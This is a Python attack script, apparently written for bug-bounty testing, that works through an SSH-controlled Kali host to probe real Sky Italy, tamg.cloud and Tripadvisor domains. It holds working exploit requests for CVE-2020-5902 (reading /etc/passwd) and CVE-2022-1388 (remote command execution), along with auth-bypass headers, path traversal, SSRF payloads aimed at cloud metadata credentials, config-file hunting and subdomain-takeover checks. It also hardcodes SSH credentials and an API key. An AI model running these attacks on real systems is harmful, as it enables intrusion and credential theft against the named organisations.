#!/usr/bin/env python3
"""
Advanced exploitation testing — deeper probes on promising targets.
Runs each test as individual short SSH commands to avoid timeouts.
"""
import paramiko
import json
import os
import time

findings = []

def ssh(cmd, timeout=30):
    c = paramiko.SSHClient()
    c.set_missing_host_key_policy(paramiko.AutoAddPolicy())
    c.connect('192.168.1.77', 22, 'kali', 'kali', timeout=10)
    _, o, e = c.exec_command(cmd, timeout=timeout)
    try:
        out = o.read().decode(errors='replace')
    except:
        out = ""
    try:
        err = e.read().decode(errors='replace')
    except:
        err = ""
    c.close()
    return out + err

def finding(sev, ftype, url, evidence):
    findings.append({"severity": sev, "type": ftype, "url": url, "evidence": evidence[:500]})
    print(f"  [!!] [{sev.upper()}] {ftype}: {url}")
    print(f"        {evidence[:200]}")

UA = "Mozilla/5.0 (bugcrowd-agenticscanner/1.0; +security-research)"
SKY = "X-Bug-Bounty:agenticscanner"

print("=" * 60)
print("  ADVANCED EXPLOITATION TESTING")
print("=" * 60)

# ═══════════════════════════════════════════════════════════
# 1. AWS API GATEWAY AUTH BYPASS on tamg.cloud
# ═══════════════════════════════════════════════════════════
print("\n[1] AWS API Gateway Auth Bypass — tamg.cloud")
print("-" * 50)

targets = [
    "https://access.graphql-prd.tamg.cloud",
    "https://access.graphql-dev.tamg.cloud",
    "https://access.payments.tamg.cloud",
    "https://access.development.personal-data.domain.tamg.cloud",
    "https://access.development.auth.domain.tamg.cloud",
]

# Try various auth bypass techniques
for url in targets:
    host = url.replace("https://", "")
    print(f"\n  [*] {host}")
    
    bypasses = [
        # AWS Cognito / custom auth headers
        f"curl -s -o /dev/null -w '%{{http_code}}' -H 'User-Agent: {UA}' -H 'Authorization: Bearer test' '{url}' 2>/dev/null",
        f"curl -s -o /dev/null -w '%{{http_code}}' -H 'User-Agent: {UA}' -H 'x-api-key: test' '{url}' 2>/dev/null", 
        f"curl -s -o /dev/null -w '%{{http_code}}' -H 'User-Agent: {UA}' -H 'X-Forwarded-For: 127.0.0.1' '{url}' 2>/dev/null",
        f"curl -s -o /dev/null -w '%{{http_code}}' -H 'User-Agent: {UA}' -H 'X-Original-URL: /' '{url}/health' 2>/dev/null",
        # Method confusion 
        f"curl -s -X OPTIONS -o /dev/null -w '%{{http_code}}' -H 'User-Agent: {UA}' '{url}' 2>/dev/null",
        # Path traversal
        f"curl -s -o /dev/null -w '%{{http_code}}' -H 'User-Agent: {UA}' '{url}/../' 2>/dev/null",
        f"curl -s -o /dev/null -w '%{{http_code}}' -H 'User-Agent: {UA}' '{url}/..%2f' 2>/dev/null",
        f"curl -s -o /dev/null -w '%{{http_code}}' -H 'User-Agent: {UA}' '{url}/%2e%2e/' 2>/dev/null",
    ]
    
    for bypass_cmd in bypasses:
        code = ssh(bypass_cmd, timeout=10).strip()
        if code and code not in ('403', '401', '000', ''):
            label = bypass_cmd.split("'")[0].split("-H")[-1].strip() if "-H" in bypass_cmd else "path"
            print(f"    [?] Non-standard response: {code} — {bypass_cmd[-60:]}")
            if code in ('200', '201', '204'):
                # Get body
                body_cmd = bypass_cmd.replace("-o /dev/null -w '%{http_code}'", "| head -c 300")
                body = ssh(body_cmd, timeout=10)
                if body.strip() and 'Missing Authentication Token' not in body:
                    finding('high', 'api_gw_auth_bypass', url, f"Code: {code}\n{body}")

# ═══════════════════════════════════════════════════════════
# 2. OIDC/OAuth Testing — auth.sky.it
# ═══════════════════════════════════════════════════════════
print("\n\n[2] OIDC/OAuth Testing — auth.sky.it")
print("-" * 50)

# Check OIDC endpoints
print("  [*] OIDC discovery...")
oidc = ssh(f"curl -sL -H '{SKY}' 'https://auth.sky.it/.well-known/openid-configuration' 2>/dev/null | head -30")
if 'issuer' in oidc.lower() or 'authorization_endpoint' in oidc.lower():
    print(f"    OIDC Config: {oidc[:300]}")
    finding('medium', 'oidc_config_exposed', 'https://auth.sky.it/.well-known/openid-configuration', oidc)

jwks = ssh(f"curl -sL -H '{SKY}' 'https://auth.sky.it/.well-known/jwks.json' 2>/dev/null | head -30")
if 'keys' in jwks.lower() or 'kty' in jwks.lower():
    print(f"    JWKS: {jwks[:200]}")
    finding('medium', 'jwks_exposed', 'https://auth.sky.it/.well-known/jwks.json', jwks)

# Check auth page for technology clues
print("  [*] Auth page analysis...")
auth_body = ssh(f"curl -sL -H '{SKY}' 'https://auth.sky.it' 2>/dev/null | head -100")
print(f"    Body snippet: {auth_body[:300]}")

# OAuth token endpoint testing
print("  [*] OAuth token endpoint...")
token_resp = ssh(
    f"curl -s -X POST -H '{SKY}' -H 'Content-Type: application/x-www-form-urlencoded' "
    f"-d 'grant_type=client_credentials&client_id=test&client_secret=test' "
    f"'https://auth.sky.it/oauth/token' 2>/dev/null | head -10"
)
print(f"    Token endpoint: {token_resp[:200]}")
if 'access_token' in token_resp:
    finding('critical', 'oauth_token_leaked', 'https://auth.sky.it/oauth/token', token_resp)

# ═══════════════════════════════════════════════════════════
# 3. F5 BigIP Testing — agentinterface.sky.it
# ═══════════════════════════════════════════════════════════
print("\n\n[3] F5 BigIP Testing — agentinterface.sky.it")
print("-" * 50)

print("  [*] F5 redirect analysis...")
f5_resp = ssh(f"curl -sI -H '{SKY}' 'https://agentinterface.sky.it' 2>/dev/null")
print(f"    Headers: {f5_resp[:400]}")

# CVE-2020-5902 variants
print("  [*] CVE-2020-5902 tests...")
cve_paths = [
    "/tmui/login.jsp/..;/tmui/locallb/workspace/fileRead.jsp?fileName=/etc/passwd",
    "/tmui/login.jsp/..;/tmui/locallb/workspace/tmshCmd.jsp?command=list+auth+user+admin",
    "/tmui/login.jsp",
    "/hsqldb",
]
for path in cve_paths:
    code = ssh(f"curl -sk -o /dev/null -w '%{{http_code}}' -H '{SKY}' --connect-timeout 5 'https://agentinterface.sky.it{path}' 2>/dev/null", timeout=10).strip()
    if code and code != '000':
        print(f"    {path} -> {code}")
        if code in ('200', '201'):
            body = ssh(f"curl -sk -H '{SKY}' --connect-timeout 5 'https://agentinterface.sky.it{path}' 2>/dev/null | head -c 300", timeout=10)
            if 'root:' in body or 'admin' in body.lower():
                finding('critical', 'f5_cve_2020_5902', f'https://agentinterface.sky.it{path}', body)

# CVE-2022-1388 (iControl REST auth bypass)
print("  [*] CVE-2022-1388 test...")
cve2 = ssh(
    f"curl -sk -o /dev/null -w '%{{http_code}}' -H '{SKY}' "
    f"-H 'Connection: X-F5-Auth-Token' -H 'X-F5-Auth-Token: ' "
    f"-H 'Authorization: Basic YWRtaW46' "
    f"'https://agentinterface.sky.it/mgmt/tm/util/bash' "
    f"-d '{{\"command\":\"run\",\"utilCmdArgs\":\"-c id\"}}' 2>/dev/null",
    timeout=10
).strip()
print(f"    CVE-2022-1388: {cve2}")

# ═══════════════════════════════════════════════════════════
# 4. IIS/ASP.NET Testing — adsmanager.sky.it
# ═══════════════════════════════════════════════════════════
print("\n\n[4] IIS/ASP.NET Testing — adsmanager.sky.it")
print("-" * 50)

print("  [*] Redirect target analysis...")
ads_resp = ssh(f"curl -sI -H '{SKY}' 'https://adsmanager.sky.it' 2>/dev/null")
print(f"    Headers: {ads_resp[:400]}")

# IIS-specific paths
iis_paths = [
    '/web.config', '/Web.config', '/iisstart.htm',
    '/elmah.axd', '/trace.axd', '/Trace.axd',
    '/_vti_bin/', '/_vti_cnf/', '/_vti_pvt/',
    '/aspnet_client/', '/Scripts/', '/Content/',
    '/.aspx', '/default.aspx', '/login.aspx',
]
for path in iis_paths:
    code = ssh(f"curl -sL -o /dev/null -w '%{{http_code}}' -H '{SKY}' --connect-timeout 5 'https://adsmanager.sky.it{path}' 2>/dev/null", timeout=10).strip()
    if code in ('200', '201'):
        body = ssh(f"curl -sL -H '{SKY}' --connect-timeout 5 'https://adsmanager.sky.it{path}' 2>/dev/null | head -c 300", timeout=10)
        print(f"    {path} -> {code}: {body[:100]}")
        if 'configuration' in body.lower() or 'connectionString' in body:
            finding('critical', 'web_config_exposed', f'https://adsmanager.sky.it{path}', body)
        if 'elmah' in path.lower() and code == '200':
            finding('high', 'elmah_exposed', f'https://adsmanager.sky.it{path}', body)

# ═══════════════════════════════════════════════════════════
# 5. Tripadvisor API with Key
# ═══════════════════════════════════════════════════════════
print("\n\n[5] Tripadvisor API Testing (with provided key)")
print("-" * 50)

apikey = "adf6d1b8-0aca-4b0c-a492-50530aadd7aa"

# Test API endpoints with HTTPS
api_endpoints = [
    f"https://api.tripadvisor.com/api/partner/2.0/doc?key={apikey}",
    f"https://api.tripadvisor.com/api/partner/2.0/location/search?key={apikey}&searchQuery=test",
    f"https://api.tripadvisor.com/api/partner/2.0/location/60745?key={apikey}",
    f"https://api.tripadvisor.com/api/partner/2.0/map/60745?key={apikey}",
]

for ep in api_endpoints:
    print(f"\n  [*] {ep[:80]}...")
    resp = ssh(f"curl -sL -H 'User-Agent: {UA}' '{ep}' 2>/dev/null | head -c 500", timeout=15)
    if resp.strip():
        print(f"    Response: {resp[:300]}")
        if 'error' not in resp.lower() and len(resp.strip()) > 20:
            # Check for excessive data exposure
            if any(x in resp.lower() for x in ['email', 'phone', 'address', 'ssn', 'credit_card']):
                finding('high', 'pii_exposure_via_api', ep[:80], resp)

# ═══════════════════════════════════════════════════════════
# 6. Nuclei — Quick targeted scan (nohup on Kali)
# ═══════════════════════════════════════════════════════════
print("\n\n[6] Launching Nuclei on Kali (background)...")
print("-" * 50)

# Prepare target list on Kali
target_list = "\n".join([
    "https://auth.sky.it",
    "https://skygo.sky.it",
    "https://abbonamento.sky.it",
    "https://agenda.apid.sky.it",
    "https://www.sky.it",
    "https://advertisingmanager.sky.it",
    "https://www.tripadvisor.com",
    "https://service.platform.tripadvisor.com",
    "https://api.production.cde.tamg.cloud",
    "https://access.graphql-prd.tamg.cloud",
    "https://access.graphql-dev.tamg.cloud",
    "https://access.payments.tamg.cloud",
])

ssh(f"echo '{target_list}' > /tmp/nuclei_targets.txt")
nuclei_cmd = (
    "nohup nuclei -l /tmp/nuclei_targets.txt "
    "-severity critical,high,medium "
    "-H 'User-Agent: bugcrowd-agenticscanner' "
    "-H 'X-Bug-Bounty:agenticscanner' "
    "-timeout 10 -retries 1 -rate-limit 15 "
    "-o /tmp/nuclei_results.txt "
    ">/tmp/nuclei_log.txt 2>&1 &"
)
ssh(nuclei_cmd)
print("  Nuclei launched in background on Kali. Results at /tmp/nuclei_results.txt")

# ═══════════════════════════════════════════════════════════
# 7. Subdomain Takeover Check
# ═══════════════════════════════════════════════════════════
print("\n\n[7] Subdomain Takeover Check")
print("-" * 50)

# Check CNAME records for sky.it subs
print("  [*] Checking sky.it CNAME records for takeover...")
takeover_subs = [
    "login.sky.it", "my.sky.it", "store.sky.it", "dev.sky.it",
    "staging.sky.it", "test.sky.it", "beta.sky.it", "cdn.sky.it",
    "static.sky.it", "media.sky.it",
]
for sub in takeover_subs:
    cname = ssh(f"dig +short CNAME {sub} 2>/dev/null | head -1", timeout=8).strip()
    if cname:
        print(f"    {sub} -> CNAME: {cname}")
        # Check if CNAME target is claimable
        if any(x in cname for x in ['.s3.amazonaws.com', '.cloudfront.net', '.herokuapp.com',
               '.azurewebsites.net', '.trafficmanager.net', '.cloudapp.azure.com',
               '.github.io', '.shopify.com', '.surge.sh', '.bitbucket.io',
               '.ghost.io', '.wordpress.com', '.tumblr.com']):
            # Verify if the CNAME target responds
            resolve = ssh(f"dig +short A {cname} 2>/dev/null | head -1", timeout=8).strip()
            nxdomain = ssh(f"dig {cname} 2>/dev/null | grep -c NXDOMAIN", timeout=8).strip()
            if nxdomain == "1" or not resolve:
                finding('critical', 'subdomain_takeover', f'https://{sub}', f'CNAME: {cname} (NXDOMAIN)')
            else:
                print(f"      {cname} resolves to {resolve}")

# Check tripadvisor
print("  [*] Checking tripadvisor.com CNAME records...")
ta_subs = ["beta.tripadvisor.com", "cdn.tripadvisor.com", "blog.tripadvisor.com",
           "activate.stg.tripadvisor.com"]
for sub in ta_subs:
    cname = ssh(f"dig +short CNAME {sub} 2>/dev/null | head -1", timeout=8).strip()
    if cname:
        print(f"    {sub} -> CNAME: {cname}")

# ═══════════════════════════════════════════════════════════
# 8. SSRF Test on Sky Italy
# ═══════════════════════════════════════════════════════════
print("\n\n[8] SSRF Testing — Sky Italy endpoints")
print("-" * 50)

ssrf_targets = [
    "https://agenda.apid.sky.it",
    "https://auth.sky.it",
    "https://skygo.sky.it",
]
ssrf_payloads = [
    "http://169.254.169.254/latest/meta-data/",
    "http://169.254.170.2/v2/credentials",
    "http://[::ffff:169.254.169.254]/latest/meta-data/",
]

for url in ssrf_targets:
    for param in ['url', 'redirect', 'next', 'callback', 'target', 'uri', 'path', 'file']:
        for payload in ssrf_payloads[:1]:  # Just test first payload
            test = f"{url}/?{param}={payload}"
            resp = ssh(
                f"curl -s -H '{SKY}' --connect-timeout 5 --max-time 8 '{test}' 2>/dev/null | head -c 200",
                timeout=12
            )
            if any(x in resp.lower() for x in ['ami-id', 'instance-id', 'security-credentials', 'ecs-agent']):
                finding('critical', 'ssrf', test, resp)

# ═══════════════════════════════════════════════════════════
# SUMMARY
# ═══════════════════════════════════════════════════════════
print("\n\n" + "=" * 60)
print(f"  ADVANCED TESTING COMPLETE — {len(findings)} findings")
print("=" * 60)

for sev in ['critical', 'high', 'medium']:
    sev_list = [f for f in findings if f['severity'] == sev]
    if sev_list:
        print(f"\n  {sev.upper()} ({len(sev_list)}):")
        for f in sev_list:
            print(f"    {f['type']}: {f['url'][:80]}")

os.makedirs('./reports/advanced', exist_ok=True)
with open('./reports/advanced/findings.json', 'w') as fp:
    json.dump(findings, fp, indent=2)

# Wait for nuclei results
print("\n\n[*] Checking Nuclei results (may take a few minutes)...")
time.sleep(10)
nuclei_result = ssh("cat /tmp/nuclei_results.txt 2>/dev/null | head -30", timeout=15)
if nuclei_result.strip():
    print(f"  Nuclei found:\n{nuclei_result[:800]}")
    with open('./reports/advanced/nuclei_results.txt', 'w') as fp:
        fp.write(nuclei_result)
else:
    print("  Nuclei still running... check /tmp/nuclei_results.txt on Kali later")

print("\n[*] Done!")
